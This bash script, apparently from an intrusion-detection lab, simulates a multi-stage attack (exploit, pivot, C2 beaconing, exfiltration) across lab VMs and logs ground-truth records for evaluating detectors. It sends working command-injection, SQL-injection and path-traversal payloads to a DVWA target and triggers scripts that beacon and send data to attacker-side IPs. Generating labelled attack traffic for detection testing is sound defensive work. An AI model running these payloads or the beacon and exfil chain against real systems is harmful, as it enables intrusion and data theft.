#!/usr/bin/env bash
# Attack script: UC5 - chuoi tan cong nhieu giai doan (exploit -> egress -> pivot -> C2 -> exfil).
# Chay o HAI may, cung --episode:
#   VM1 (Kali):  bash attacks/uc5/run_uc5_chain.sh --role vm1
#       Giai doan 1 (exploit): payload CMDi/SQLi/path traversal vao DVWA tren VM3 -> Zeek signature.
#       In ra episode id; truyen cho buoc sau.
#   VM3 (web, sau khi "chiem quyen"): bash attacks/uc5/run_uc5_chain.sh --role vm3 --episode <id>
#       Giai doan 2-3: run_uc1_lateral.sh --mode dmz  (egress trai ma tran + pivot DMZ->LAN)
#       Giai doan 4  : run_beacon.py toi VM1_C2_IP:80 (C2)
#       Giai doan 5  : run_exfil.py toi VM1_UPDATE_IP:80 (exfil; dich duoc tuong lua cho phep nen ket noi hoan tat)
#   Cac script con tu ghi ground_truth cua UC1/UC3/UC4; script nay them 1 dong uc5 cho moi giai doan.
#
# Usage:
#   bash attacks/uc5/run_uc5_chain.sh --role vm1|vm3 [--episode ID] [--stage-delay SEC] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

ROLE=""
EPISODE_ID=""
STAGE_DELAY=60
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --role) ROLE="${2:-}"; shift 2 ;;
    --episode) EPISODE_ID="${2:-}"; shift 2 ;;
    --stage-delay) STAGE_DELAY="${2:-60}"; shift 2 ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help)
      echo "Usage: $0 --role vm1|vm3 [--episode ID] [--stage-delay SEC] [--gt-file PATH]"
      exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done
[[ "$ROLE" == vm1 || "$ROLE" == vm3 ]] || die "Can --role vm1|vm3"
[[ -n "$EPISODE_ID" ]] || EPISODE_ID="ep-uc5-$(date -u +%Y%m%dT%H%M%SZ)-$$"
[[ "$EPISODE_ID" =~ ^[A-Za-z0-9_-]+$ ]] || die "episode id chi gom chu/so/_/-"
export GROUND_TRUTH_LOG="$GT_FILE"

stage_gt() {  # stage src dest start
  printf '{"episode_id":"%s","uc":"uc5","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"uc5_stage_%s"}\n' \
    "$EPISODE_ID" "$4" "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$2" "$3" "$1" >> "$GT_FILE"
}
now() { date -u +%Y-%m-%dT%H:%M:%SZ; }

if [[ "$ROLE" == vm1 ]]; then
  log "[UC5] episode=$EPISODE_ID  (truyen --episode nay cho buoc VM3)"
  t0="$(now)"
  base="http://${VM3_IP}/dvwa"
  curl -s -m 5 -X POST "$base/vulnerabilities/exec/" -d "ip=127.0.0.1;cat+/etc/passwd&Submit=Submit" >/dev/null || true
  curl -s -m 5 -X POST "$base/vulnerabilities/exec/" -d "ip=127.0.0.1%26%26whoami&Submit=Submit" >/dev/null || true
  curl -s -m 5 "$base/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user,password+FROM+users--&Submit=Submit" >/dev/null || true
  curl -s -m 5 "$base/vulnerabilities/fi/?page=../../../../etc/passwd" >/dev/null || true
  stage_gt exploit "$VM1_IP" "$VM3_IP" "$t0"
  log "[UC5] exploit xong. Tren VM3 chay: bash attacks/uc5/run_uc5_chain.sh --role vm3 --episode $EPISODE_ID"
  exit 0
fi

# --- role vm3 ---
log "[UC5] episode=$EPISODE_ID role=vm3 stage-delay=${STAGE_DELAY}s"
t="$(now)"
bash "$REPO_ROOT/attacks/uc1/run_uc1_lateral.sh" --mode dmz --gt-file "$GT_FILE"
stage_gt egress "$VM3_IP" "$VM1_C2_IP" "$t"
stage_gt pivot "$VM3_IP" "$VM4_IP" "$t"
sleep "$STAGE_DELAY"

t="$(now)"
python3 "$REPO_ROOT/attacks/uc4/run_beacon.py" --dest-ip "$VM1_C2_IP" --port 80 --count 12 --interval 10 --src-host "$VM3_IP" --gt-file "$GT_FILE" >/dev/null
stage_gt c2 "$VM3_IP" "$VM1_C2_IP" "$t"
sleep "$STAGE_DELAY"

t="$(now)"
python3 "$REPO_ROOT/attacks/uc3/run_exfil.py" --dest-ip "$VM1_UPDATE_IP" --port 80 --size-mb 15 --src-host "$VM3_IP" --gt-file "$GT_FILE" >/dev/null
stage_gt exfil "$VM3_IP" "$VM1_UPDATE_IP" "$t"
log "[UC5] chuoi hoan tat; ground_truth o $GT_FILE (episode=$EPISODE_ID)"
